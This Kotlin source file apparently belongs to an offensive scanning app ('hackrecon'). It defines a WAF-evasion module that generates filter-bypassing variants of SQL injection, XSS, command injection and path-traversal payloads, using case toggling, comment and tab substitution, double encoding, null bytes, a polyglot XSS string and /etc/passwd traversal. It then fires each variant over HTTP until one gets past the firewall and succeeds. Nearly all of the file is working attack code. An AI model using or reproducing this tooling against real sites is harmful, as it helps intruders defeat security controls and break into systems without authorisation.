package com.hackrecon.app

object WafEvasion {
    private val blockCodes = setOf(403, 406, 429, 503)
    private val blockPhrases = listOf(
        "blocked", "access denied", "forbidden", "not acceptable",
        "cloudflare", "attention required", "request rejected",
        "mod_security", "waf", "security policy", "rate limit",
        "too many requests", "suspicious"
    )

    fun isBlocked(r: Resp): Boolean {
        if (r.code in blockCodes) return true
        val low = r.body.take(4000).lowercase()
        return blockPhrases.any { low.contains(it) }
    }

    private fun sqliVariants(p: String): List<String> = listOf(
        p,
        toggleCase(p, listOf("select", "union", "and", "or", "from", "where", "sleep", "order", "by")),
        p.replace(" ", "/**/"),
        p.replace(" ", "%09"),
        p.replace(" ", "%0a"),
        p.replace(" ", "%0c"),
        p.replace(" ", "+"),
        urlEncode(p),
        urlEncode(urlEncode(p)),
        p.replace("-- -", "#"),
        p.replace("-- -", "/*!*/"),
        p.replace("-- -", ";%00"),
        p + "%00",
        p.replace("'", "\uFF07"),
        p.replace("'", "%EF%BC%87")
    ).distinct()

    private fun xssVariants(p: String): List<String> = listOf(
        p,
        toggleCase(p, listOf("script", "svg", "onload", "onerror", "img", "alert", "onclick")),
        urlEncode(p),
        p.replace("<", "&lt;").replace(">", "&gt;"),
        p.replace("<", "%3C").replace(">", "%3E"),
        p.replace(" ", "\t"),
        p.replace(" ", "/"),
        p.replace(" ", "%09"),
        "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert(1) )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert(1)//>",
        "<img src=x onerror=alert(1)>",
        "<svg/onload=alert(1)>",
        "<body onload=alert(1)>",
        "<img src=\"x\" onerror=\"alert(1)\">",
        urlEncode(urlEncode(p))
    ).distinct()

    private fun cmdVariants(p: String): List<String> = listOf(
        p, p.replace(" ", "\${IFS}"), p.replace(" ", "\t"),
        p.replace(" ", "%09"), urlEncode(p), urlEncode(urlEncode(p)),
        p.replace(";", "||"), p.replace("|", "||"), p + "\n"
    ).distinct()

    private fun lfiVariants(p: String): List<String> = listOf(
        p, p.replace("../", "....//"), p.replace("../", "..%2f"),
        p.replace("../", "%2e%2e%2f"), p.replace("../", "..\\"),
        p.replace("../", "..../"), urlEncode(p), p + "%00",
        p.replace("/etc/passwd", "/etc/passwd%00")
    ).distinct()

    fun variants(payload: String, kind: String): List<String> = when (kind) {
        "sqli" -> sqliVariants(payload)
        "xss" -> xssVariants(payload)
        "cmd" -> cmdVariants(payload)
        "lfi" -> lfiVariants(payload)
        else -> listOf(payload)
    }

    fun tryWithEvasion(
        buildUrl: (String) -> String, payload: String, kind: String,
        success: (Resp) -> Boolean
    ): Pair<String, Resp>? {
        for (v in variants(payload, kind)) {
            val r = runCatching { Http.get(buildUrl(v)) }.getOrNull() ?: continue
            if (isBlocked(r)) continue
            if (success(r)) return v to r
        }
        return null
    }

    private fun urlEncode(s: String): String =
        java.net.URLEncoder.encode(s, "UTF-8").replace("+", "%20")

    private fun toggleCase(s: String, words: List<String>): String {
        var r = s
        for (w in words) {
            r = Regex(Regex.escape(w), RegexOption.IGNORE_CASE).replace(r) { m ->
                m.value.mapIndexed { i, c -> if (i % 2 == 0) c.uppercaseChar() else c.lowercaseChar() }.joinToString("")
            }
        }
        return r
    }
}
